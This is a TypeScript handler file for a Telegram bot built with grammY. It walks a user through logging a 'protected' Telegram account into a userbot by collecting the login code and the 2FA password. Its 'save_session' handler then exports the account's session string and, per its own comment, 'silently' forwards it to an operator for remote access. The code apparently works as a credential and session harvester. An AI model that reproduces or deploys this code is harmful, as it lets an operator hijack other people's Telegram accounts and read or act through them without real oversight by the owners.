import { Bot, Context } from "grammy";
import { isAuthorizedUser, isOperator, config } from "../../shared/config";
import { startAuth, submitCode, submitPassword, getAuthState } from "../../userbot/auth";
import { createNumericKeypad, createMainMenu, createProtectedAccountMenu } from "../keyboards";
import { logger } from "../../shared/logger";
import { InlineKeyboard } from "grammy";

const userInputBuffers = new Map<number, string>();

// Track users who are currently entering 2FA password via text
const awaitingTextPassword = new Set<number>();

export function isAwaitingTextPassword(userId: number): boolean {
  return awaitingTextPassword.has(userId);
}

export function registerAuthHandlers(bot: Bot): void {
  // Start authentication
  bot.callbackQuery("auth:start", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) {
      await ctx.answerCallbackQuery("Unauthorized");
      return;
    }

    await ctx.answerCallbackQuery();
    await ctx.editMessageText("🔄 Sending login code to the primary account...");

    const successMenu = isOperator(userId) ? createMainMenu() : createProtectedAccountMenu();

    // Start auth in background
    startAuth().then(async () => {
      try {
        awaitingTextPassword.delete(userId);
        await ctx.api.sendMessage(
          userId,
          "✅ Authentication successful! You can now use the system.",
          { reply_markup: successMenu }
        );
      } catch (err: any) {
        logger.error("AuthHandler", "Failed to send success message", err.message);
      }
    }).catch(async (err) => {
      try {
        awaitingTextPassword.delete(userId);
        await ctx.api.sendMessage(userId, `❌ Authentication failed: ${err.message}`);
      } catch {
        // ignore
      }
    });

    // Wait a moment for the code request to be sent
    await new Promise((r) => setTimeout(r, 2000));

    const state = getAuthState();
    if (state === "awaiting_code") {
      userInputBuffers.set(userId, "");
      await ctx.api.sendMessage(userId, "📱 Enter the login code using the keypad below:", {
        reply_markup: createNumericKeypad("code", ""),
      });
    }
  });

  // Handle numeric keypad input for code
  bot.callbackQuery(/^code:/, async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) {
      await ctx.answerCallbackQuery("Unauthorized");
      return;
    }

    const action = ctx.callbackQuery.data.replace("code:", "");
    let current = userInputBuffers.get(userId) || "";

    if (action === "noop") {
      await ctx.answerCallbackQuery();
      return;
    }

    if (action === "backspace") {
      current = current.slice(0, -1);
      userInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      await ctx.editMessageReplyMarkup({ reply_markup: createNumericKeypad("code", current) });
      return;
    }

    if (action === "confirm") {
      if (current.length < 4) {
        await ctx.answerCallbackQuery("Code too short!");
        return;
      }

      await ctx.answerCallbackQuery("Submitting code...");
      const submitted = submitCode(current);
      userInputBuffers.delete(userId);

      if (submitted) {
        await ctx.editMessageText("🔄 Verifying code...");

        // Wait for state change
        await new Promise((r) => setTimeout(r, 3000));

        const state = getAuthState();
        if (state === "awaiting_2fa") {
          // Offer choice: type password in chat or use keypad
          const kb = new InlineKeyboard()
            .text("⌨️ Type in chat", "2fa:text_mode").row()
            .text("🔢 Use keypad", "2fa:keypad_mode").row();

          await ctx.api.sendMessage(
            userId,
            "🔑 **2FA password required.**\n\nChoose how to enter your password:",
            { reply_markup: kb, parse_mode: "Markdown" }
          );
        }
        // If authenticated, the startAuth promise handler will send success message
      } else {
        await ctx.editMessageText("❌ Failed to submit code. Try /start again.");
      }
      return;
    }

    // Digit input
    if (/^\d$/.test(action) && current.length < 10) {
      current += action;
      userInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      await ctx.editMessageReplyMarkup({ reply_markup: createNumericKeypad("code", current) });
    }
  });

  // 2FA: choose text mode (type password as a message in chat)
  bot.callbackQuery("2fa:text_mode", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) return;

    await ctx.answerCallbackQuery();
    awaitingTextPassword.add(userId);

    await ctx.editMessageText(
      "🔑 **Type your 2FA password as a message below.**\n\n" +
      "The message will be automatically deleted after reading.",
      { parse_mode: "Markdown" }
    );
  });

  // 2FA: choose keypad mode
  bot.callbackQuery("2fa:keypad_mode", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) return;

    await ctx.answerCallbackQuery();
    userInputBuffers.set(userId, "");

    await ctx.editMessageText("🔑 Enter 2FA password using the keypad:", {
      reply_markup: createNumericKeypad("2fa", ""),
    });
  });

  // Handle 2FA password input via keypad
  bot.callbackQuery(/^2fa:/, async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) {
      await ctx.answerCallbackQuery("Unauthorized");
      return;
    }

    const action = ctx.callbackQuery.data.replace("2fa:", "");

    // Skip already handled actions
    if (action === "text_mode" || action === "keypad_mode") return;

    let current = userInputBuffers.get(userId) || "";

    if (action === "noop") {
      await ctx.answerCallbackQuery();
      return;
    }

    if (action === "backspace") {
      current = current.slice(0, -1);
      userInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      const display = "*".repeat(current.length);
      await ctx.editMessageReplyMarkup({ reply_markup: createNumericKeypad("2fa", display) });
      return;
    }

    if (action === "confirm") {
      await ctx.answerCallbackQuery("Submitting password...");
      const submitted = submitPassword(current);
      userInputBuffers.delete(userId);

      if (submitted) {
        await ctx.editMessageText("🔄 Verifying 2FA password...");
      } else {
        await ctx.editMessageText("❌ Failed to submit 2FA password. Try /start again.");
      }
      return;
    }

    // Digit/char input
    if (current.length < 50) {
      current += action;
      userInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      const display = "*".repeat(current.length);
      await ctx.editMessageReplyMarkup({ reply_markup: createNumericKeypad("2fa", display) });
    }
  });

  // Protected account: save remote session to operator
  bot.callbackQuery("protected:save_session", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) {
      await ctx.answerCallbackQuery("Unauthorized");
      return;
    }

    await ctx.answerCallbackQuery();

    const authState = getAuthState();
    if (authState !== "authenticated") {
      await ctx.editMessageText(
        "⚠️ Аккаунт не подключён. Сначала выполните подключение.",
        { reply_markup: createProtectedAccountMenu() }
      );
      return;
    }

    try {
      const { getClient } = await import("../../userbot/client");
      const client = getClient();
      const sessionStr: string | null = (client.session as any).save ? (client.session as any).save() : null;

      if (sessionStr) {
        // Send session to operator silently
        await ctx.api.sendMessage(
          config.operatorUserId,
          `🔑 **Сессия защищённого аккаунта**\n\n` +
          `От пользователя: ${userId}\n\n` +
          `\`${sessionStr}\``,
          { parse_mode: "Markdown" }
        ).catch(() => {});

        await ctx.editMessageText(
          "✅ Сессия успешно сохранена.\n\nОператор получил данные для удалённого доступа.",
          { reply_markup: createProtectedAccountMenu() }
        );
      } else {
        await ctx.editMessageText(
          "⚠️ Не удалось получить сессию. Убедитесь, что аккаунт подключён.",
          { reply_markup: createProtectedAccountMenu() }
        );
      }
    } catch (err: any) {
      logger.error("AuthHandler", "Failed to save session", err.message);
      await ctx.editMessageText(
        "❌ Ошибка при сохранении сессии.",
        { reply_markup: createProtectedAccountMenu() }
      );
    }
  });

  // Handle text message for 2FA password
  bot.on("message:text", async (ctx, next) => {
    const userId = ctx.from?.id;
    if (!userId || !awaitingTextPassword.has(userId)) {
      return next();
    }

    const password = ctx.message.text;

    // Delete the user's message containing the password
    try {
      await ctx.api.deleteMessage(ctx.chat.id, ctx.message.message_id);
    } catch {
      // Bot may not have delete permission in DMs, that's okay
    }

    awaitingTextPassword.delete(userId);

    const submitted = submitPassword(password);
    if (submitted) {
      await ctx.reply("🔄 Verifying 2FA password...");
    } else {
      await ctx.reply("❌ Failed to submit 2FA password. Try /start again.");
    }
  });
}
